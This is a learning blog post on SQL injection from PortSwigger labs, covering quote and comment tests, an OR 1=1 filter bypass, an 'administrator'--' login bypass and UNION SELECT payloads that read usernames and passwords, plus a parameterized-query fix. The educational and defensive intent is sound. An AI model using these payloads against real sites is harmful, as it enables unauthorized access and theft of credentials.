---
title: "SQL Injection Basics: From a Single Quote to a UNION Attack"
author: "Hafi"
publish_date: 2026-12-30
category: "Security"
tags: ["sql injection", "security", "portswigger"]
description: "My notes on SQL injection from PortSwigger: testing with a quote, showing hidden data, bypassing a login, and preparing a UNION attack."
image: "/images/sql-injection/sql-injection-cover.webp"
imageAlt: "Terminal showing a UNION SELECT payload with NULL values, where the second column accepts a string"
draft: false
featured: false
---

I'm learning SQL injection through [PortSwigger's Web Security Academy](https://portswigger.net/web-security/sql-injection), and these are my notes from this morning. I'm writing them down so I can come back to the steps later without starting over.

They cover how to check whether a parameter is vulnerable, what a simple injection can do, and how to prepare a UNION attack.

> **A note before you read on.** This is a learning write-up, and I ran every example in PortSwigger's own lab environment. SQL injection against a site you don't own is illegal, even "just to look". Only practise on labs built for it, such as the Web Security Academy, or on a system you have written permission to test.

---

## Why SQL Injection Happens

SQL injection happens when an application puts user input directly into a query. Take a shop page that filters products by category:

```text
https://insecure-website.com/products?category=Gifts
```

Behind that page, the query might look like this:

```sql
SELECT id, name, price FROM products
WHERE category = 'Gifts' AND released = 1;
```

The `released = 1` part hides products that are not public yet. If `Gifts` is pasted in as plain text, the database can't tell which part came from the developer and which part came from the visitor.

Think of a form letter with a blank for your name. You are supposed to write only a name, but if you write "Hafi. Also, please open the safe", the reader sees one complete letter and follows all of it.

---

## Testing with a Quote and a Comment

Two small inputs do most of the work here:

- **A single quote (`'`)** closes the string earlier than the developer planned.
- **A double dash (`--`)** starts a comment, so the database ignores the rest of the line.

### 1. Send Only the Quote

```text
https://insecure-website.com/products?category=Gifts'
```

If the input goes straight into the query, there is now one quote too many. The query breaks, and the page may show an error or behave differently.

### 2. Add the Comment

```text
https://insecure-website.com/products?category=Gifts'--
```

The query becomes:

```sql
SELECT id, name, price FROM products
WHERE category = 'Gifts'--' AND released = 1;
```

Everything after `--` is ignored, so the query is valid again. **An error with `'` that disappears with `'--` is a strong sign that the parameter is vulnerable.**

A page without an error is not proof by itself. A safe application also shows no error, because it simply looks for a category literally named `Gifts'--` and finds nothing. That is why I compare both responses.

---

## Showing Hidden Data

The comment already removed `AND released = 1`, so unreleased gifts appear. To show every product in every category, add a condition that is always true:

```text
https://insecure-website.com/products?category=Gifts'+OR+1=1--
```

In a URL, `+` stands for a space. The database receives:

```sql
SELECT id, name, price FROM products
WHERE category = 'Gifts' OR 1=1--' AND released = 1;
```

Since `1=1` is true for every row, the filter no longer filters anything.

Be careful with `OR 1=1`, even in a permitted test. The same input may also be used in an `UPDATE` or `DELETE` query, where it would affect every row.

---

## Logging In Without a Password

The same idea works on a vulnerable login form. Enter `administrator'--` as the username and leave the password empty:

```sql
SELECT * FROM users
WHERE username = 'administrator'--' AND password = '';
```

The password check is now part of a comment. The query returns the administrator's row, and an application that only checks whether a row came back will log you in.

---

## Preparing a UNION Attack

So far, the data still comes from the table the developer chose. `UNION` goes further because it **combines the results of two queries**, so a second `SELECT` can read from somewhere else.

It has two rules:

- Both queries must return the **same number of columns**.
- The **data types** in each column must be compatible.

The next steps find out both.

### 1. Count the Columns with ORDER BY

`ORDER BY 1` sorts by the first column, `ORDER BY 2` by the second, and so on. Increase the number until something breaks:

```text
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' ORDER BY 4--
```

With the products query, 1 to 3 work and 4 fails. In PostgreSQL, the error looks like this:

```text
ORDER BY position 4 is not in select list
```

The query has **three columns**: the last number that worked, not the one that failed.

### 2. Confirm with UNION SELECT NULL

Now use the same number of `NULL` values:

```text
' UNION SELECT NULL,NULL,NULL--
```

We don't know the column types yet, and `NULL` fits almost all of them. If the count is right, the query works and adds one empty row. If it is wrong, PostgreSQL answers with:

```text
each UNION query must have the same number of columns
```

### 3. Find a Column That Accepts Text

Useful data, such as usernames, is usually text. To find a column that can hold it, replace one `NULL` at a time with a string:

```text
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--
' UNION SELECT NULL,NULL,'a'--
```

In this example, `id` and `price` are integers, so the first and third fail:

| Column tested | Result |
|---|---|
| 1 (`id`) | `invalid input syntax for type integer: "a"` |
| 2 (`name`) | Works, and `a` appears in the results |
| 3 (`price`) | `invalid input syntax for type integer: "a"` |

The second column is the one that can carry text.

> Count the columns, confirm with `NULL`, then look for the text column.

---

## Retrieving Data from Another Table

Once you know how many columns there are and which ones hold text, you can read from a different table through the same vulnerable URL. The one condition is that you need to **know the table and column names** you want.

### When You Have Enough Text Columns

If two columns accept text, put one value in each:

```text
' UNION SELECT username, password, NULL FROM users--
```

Each row from `users` now comes back in place of a product, with the username and password sitting in the two text columns.

### When You Only Have One Text Column

Sometimes only one column accepts text, and the others are integers or another type. In the products example, only the second column (`name`) is text, so `username` and `password` can't each get their own column.

The trick is to **join the values into one string** and put it in that single column. In PostgreSQL, `||` concatenates text:

```text
' UNION SELECT NULL, username || '~' || password, NULL FROM users--
```

Each row returns one value like `administrator~s3cret`. I add a separator such as `~` so I can tell where the username ends and the password begins:

```text
administrator~s3cret
wiener~peter
```

The concatenation operator is another thing that differs between databases: PostgreSQL and Oracle use `||`, while MySQL needs `CONCAT(username, '~', password)`.

---

## Common Mistakes

### Differences Between Databases

**Problem:** a payload that should work returns an error.

**Why it happens:** each database has its own syntax. MySQL needs a space after `--`, and Oracle traditionally requires a `FROM` in every `SELECT`.

**Solution:** adjust the payload to the database:

```sql
-- MySQL: the comment needs a space after the dashes
' UNION SELECT NULL,NULL,NULL-- -

-- Oracle: select from the built-in dual table
' UNION SELECT NULL,NULL,NULL FROM dual--
```

PortSwigger keeps a [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet) with more of these differences.

### Waiting for a Visible Error

**Problem:** the page never shows a database error.

**Why it happens:** many applications hide errors behind a generic page.

**Solution:** compare the responses instead. A different status code, a missing list, or an extra row can tell you the same thing.

---

## Preventing It in Code

All of these examples depend on input being treated as part of the SQL. A **parameterized query** sends the two separately:

```javascript
// Vulnerable: input becomes part of the SQL
db.query(`SELECT id, name, price FROM products WHERE category = '${category}'`);

// Safe: input is only ever a value
db.query("SELECT id, name, price FROM products WHERE category = $1", [category]);
```

With the second version, `Gifts'--` is just a strange category name that returns no rows.

---

## Final Thoughts

This is the order I want to remember:

1. Compare `'` with `'--` to see whether the input reaches the query.
2. Use `ORDER BY` to count the columns.
3. Confirm the count with `UNION SELECT NULL`.
4. Replace each `NULL` with `'a'` to find a text column.
5. Read from another table by name, concatenating values when columns are scarce.

What stands out to me is that every step is a small question to the database, and an error is also an answer.

The next thing I want to learn is how to find the table and column names when they aren't obvious, by reading the database's own metadata. If you spot something I got wrong, I'd be happy to [hear from you](mailto:work@hadiset.com).
